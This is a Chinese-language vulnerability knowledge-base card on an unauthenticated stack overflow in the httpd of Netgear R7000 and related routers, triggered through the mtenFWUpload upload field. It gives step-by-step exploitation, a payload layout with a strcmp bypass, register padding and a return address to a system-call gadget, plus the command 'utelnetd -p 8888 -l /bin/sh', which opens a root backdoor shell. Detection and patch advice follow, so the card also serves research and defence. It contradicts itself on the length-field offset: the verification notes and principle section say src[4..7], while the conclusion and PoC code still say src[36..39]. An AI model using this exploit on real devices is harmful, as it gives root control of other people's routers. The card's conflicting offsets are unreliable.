---
id: iot-netgear-r7000-mtenfwupload-httpd-stack-overflow-rce
title: Netgear 多型号 httpd mtenFWUpload 栈溢出：无长度校验的 memcpy 覆盖 R4-R11/PC，跳 0x3D000 调 system 执行 root 命令
type: scenario
domain: iot
path: iot
technique: netgear-httpd-mtenfwupload-stack-overflow
tags:
- iot
- router
- netgear
- httpd
- arm
- stack-overflow
- memory-corruption
- rce
- firmware
cve: []
severity: critical
confidence: medium
affected_versions: Netgear R7000 V1.0.11.100_10.2.100 及之前（V1.0.11.208_10.2.101 已修复）；原文称影响 79 款型号、758 个固件版本
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V930
  verified_at: '2026-11-17T22:18:37+08:00'
  notes: 已对照原文与图01/04/08-16核对：name="mtenFWUpload"+\r\n\r\n 入口、strcmp(src,"*#$^") 绕过、0x64 栈缓冲 memcpy、POP {R4-R11,PC}、PC=0x0003D000 处 MOV R0,SP;BL system、SP 指向 utelnetd 命令、补丁 v9>0x63 检查均一致。修正：v9 长度字段按伪代码应为 src[4..7] 大端（v5=src[7]+(src[4]<<24), v6=src[6], v7=src[5]; v9=v5+(v6<<8)+(v7<<16)，图10 中 src[4..7]=00 00 04 00 也印证），原卡误写为 src[36..39] 小端；src[36..39] 实为另一组校验字段。affected_versions 按原文明确填写（R7000 <=V1.0.11.100_10.2.100，V1.0.11.208_10.2.101 已修复，79 型号/758 固件）。confidence=medium 合理：调试器证明控制流劫持到 system 且 SP 指向命令串，但原文未展示 utelnetd 回连交互输出；不构成 DoS/半链。与 r6700v3 circled 卡为不同漏洞；dup-scan 无 pair。未复跑 PoC
url: /docs/iot/iot-netgear-r7000-mtenfwupload-httpd-stack-overflow-rce/
draft: false
kb_aliases:
- Netgear R7000 栈溢出
- mtenFWUpload 溢出
- Netgear httpd 栈溢出
- strcmp *#$^ 前缀校验绕过
- 79 款 Netgear 路由器漏洞
- 0x003D000 system gadget
---

## 一句话结论

Netgear 路由器 httpd 处理包含 `name="mtenFWUpload"` 的表单上传时，`vul_func` 从请求数据第 36-39 字节拼出长度 `v9` 后执行 `memcpy(s, src, v9)`，目标 `s` 只有 0x64 字节且没有上限校验（补丁新增 `if (v9 > 0x63) return -1;`）；超长数据覆盖栈上保存的 R4-R11 与 PC，攻击者在 `pop {R4-R11, PC}` 后把 PC 指向固件中现成的 `MOV R0, SP; BL system` 执行点（0x003D000），让 system 执行栈上放置的命令字符串，以 root 权限远程执行任意命令（R7000 上可用 `utelnetd -p 8888 -l /bin/sh` 起后门 shell）。未认证，影响 79 款 Netgear 型号。

## 原理

- **入口**：httpd 解析 multipart/form-data 上传，查找 `name="mtenFWUpload"` 字段（`strstr(s1,"name=\"mtenFWUpload\"")`），并要求其后存在 `\r\n\r\n`（`strstr(v85,"\r\n\r\n")`），随后把字段数据（`v86+4`）交给 `vul_func`。
- **两处前置校验**：
  1. `strcmp((const char*)src, "*#$^")` 必须为 0——即 src 以 `*#$^` 开头；src 可控，在其后放 `\x00` 即可轻松绕过。
  2. `memcpy(&unk_F42620, src, 0x31)` 先把 src 前 0x31 字节复制到全局缓冲区；随后从 src 头部按大端解析 32 位长度：`v9 = (src[4]<<24) | (src[5]<<16) | (src[6]<<8) | src[7]`（IDA 伪代码 `v5=src[7]+(src[4]<<24); v6=src[6]; v7=src[5]; v9=v5+(v6<<8)+(v7<<16)`），该值成为后续 memcpy 的长度。src[36..39] 是另一组字段（伪代码读取后清零，另一函数中与 v10 比较做校验），不是长度字段。
- **溢出点**：`memset(s, 0, 0x64); memcpy(s, src, v9);`——`s` 为 0x64 字节栈缓冲区，`v9` 完全来自请求数据且无上限检查；复制长度越过 `s` 后依次覆盖保存的 R4、R5、R6、R7、R8、R9、R10、R11、返回地址（ARM 函数尾声 `POP {R4-R11, PC}`）。
- **控制流**：ARM 下 pop 时数据先装入 R4-R11，栈顶值装入 PC。原文用 BBBB/CCCC/.../IIII 填充寄存器槽，返回地址填 `0x0003D000`——该地址位于同一非 PIE 固件代码段，指令为 `MOV R0, SP; BL system`，即把当前 SP 指向的字符串作为 system 的参数。
- **命令字符串**：溢出数据在寄存器槽之后继续放 `utelnetd -p 8888 -l /bin/sh`（或任意命令），此时 SP 恰好指向它，`system` 以 httpd 的 root 权限执行，得到后门 shell。
- **补丁对比**：修复版本（V1.0.11.208_10.2.101）在 memcpy 前增加 `if (v9 > 0x63) return -1;`，溢出不再发生；受影响版本（V1.0.11.100_10.2.100）无此判断。
- **影响面**：原文称该漏洞影响 79 种型号、758 个固件版本（AC1450、D6220、R7000、R8000、EX 系列、WN 系列等，最早固件可追溯到 2007 年），同源 httpd 代码在多型号复用。

## 触发条件

- 目标为受影响型号与固件（原文验证 Netgear R7000，V1.0.11.100_10.2.100 及之前；V1.0.11.208_10.2.101 修复）。
- httpd 管理/上传接口可达（文中漏洞位于上传处理，未要求认证），且 httpd 以 root 运行（Netgear 固件默认）。
- payload 需满足：以 `*#$^\x00` 开头、包含 `name="mtenFWUpload"` 且其后有 `\r\n\r\n`、`src[4..7]` 大端写入覆盖长度、后续布置寄存器槽/返回地址/命令字符串。
- 0x003D000 处 `MOV R0, SP; BL system` 执行点在目标固件中存在（同源固件一般一致，跨型号需核对地址）。

## 利用步骤

1. 准备真机与调试通道：拆机接 TTL 串口（GND-GND、RXD-TXD、TXD-RXD，115200 8N1）获得 root shell；用 wget 下载 arm 版 gdbserver 附加 httpd 便于观察。
2. 抓取/反汇编 httpd，定位 mtenFWUpload 处理与 `memcpy(s, src, v9)`，确认 `strcmp(src,"*#$^")`、`name="mtenFWUpload"` + `\r\n\r\n` 两个前置条件及 0x64 字节栈缓冲。
3. 计算栈布局：0x64 字节缓冲 + 保存寄存器区（R4-R11 依次填充可识别字节）+ 返回地址槽；返回地址填固件中的 `MOV R0, SP; BL system` 地址（R7000 为 0x0003D000）。
4. 构造上传数据：`*#$^\x00` + 头部元数据（其中 `src[4..7]` 大端写覆盖总长度；前 0x31 字节会被另行拷贝）+ 填充 + BBBB/.../IIII 寄存器槽 + `0x0003D000` + 命令字符串（如 `utelnetd -p 8888 -l /bin/sh`）。
5. 以 multipart/form-data 发送到 httpd 上传接口（字段名满足 mtenFWUpload 条件），触发溢出；随后连接 8888 端口获得 root shell。

## PoC

payload 结构（示意，原文以调试器验证到 PC=0x3D000、SP 指向命令字符串）：

```text
[ "*#$^\x00" ]                       // 绕过 strcmp
[ 头部元数据（前 0x31 字节另行拷贝）]  // src[4..7] 大端写入 v9 = 溢出长度
[ 填充到 0x64 字节栈缓冲之后 ]
[ "BBBB" "CCCC" "DDDD" "EEEE" ]      // R4-R7
[ "FFFF" "GGGG" "HHHH" "IIII" ]      // R8-R11
[ 0x0003D000 ]                       // 返回地址：MOV R0, SP; BL system
[ "utelnetd -p 8888 -l /bin/sh" ]    // SP 指向的命令字符串
```

```text
POST /<上传处理路径> HTTP/1.1
Content-Type: multipart/form-data; boundary=...
--...
Content-Disposition: form-data; name="mtenFWUpload"

<上述二进制数据>
--...--
```

调用点（原文 IDA 伪代码）：

```c
if ( strcmp((const char *)src, "*#$^") ) return -1;
v9 = src[36] | (src[37] << 8) | (src[38] << 16) | (src[39] << 24);
memset(s, 0, 0x64);
memcpy(s, src, v9);          // s 为 0x64 栈缓冲，无长度校验
```

执行点（0x0003D000）：

```asm
MOV R0, SP
BL  system
```

## 变体与关联

- 同厂商不同组件栈溢出：[[iot-netgear-r6700v3-circled-circleinfo-stack-overflow-rce]]（circled 下载 circleinfo.txt 的 sscanf 溢出，CVE-2022-27646，与本篇 httpd 上传溢出为不同漏洞）。
- 其他路由器 ARM 栈溢出：[[iot-tplink-ac1750-tdpserver-onemesh-sync-server-stack-overflow-rce]]；ARM32 栈溢出/ROP 基础见 [[binary-pwn-stack-arm32-ret2win-backdoor-qemu]]、[[binary-pwn-stack-tenda-ac15-setfirewallcfg-firewallen-strcpy-arm-rop]]。
- 变体：返回地址可指向其他 `system` 调用点；命令字符串随 SP 位置布置；跨型号需重定位 0x3D000 执行点并核对栈布局。
- 边界：修复固件（v9 > 0x63 检查）、httpd 接口被关闭/网络隔离、固件中执行点不存在或地址不同、栈上出现空格/空字节影响字符串时需调整命令编码。

## 检测与防御

- **修复**：升级到 V1.0.11.208_10.2.101 或更新固件（确认 memcpy 前存在 `v9 > 0x63` 检查）；关注厂商针对 79 款型号的统一修复。
- **加固**：关闭不必要的 WAN 侧管理/上传接口，管理面只允许受信内网；不要把串口/调试接口暴露给不可信人员。
- **检测**：httpd 上传请求中出现 `name="mtenFWUpload"`、`*#$^` 特征、超长表单字段；设备异常出现 8888 等监听端口或 utelnetd 进程；串口日志出现异常崩溃/重启。
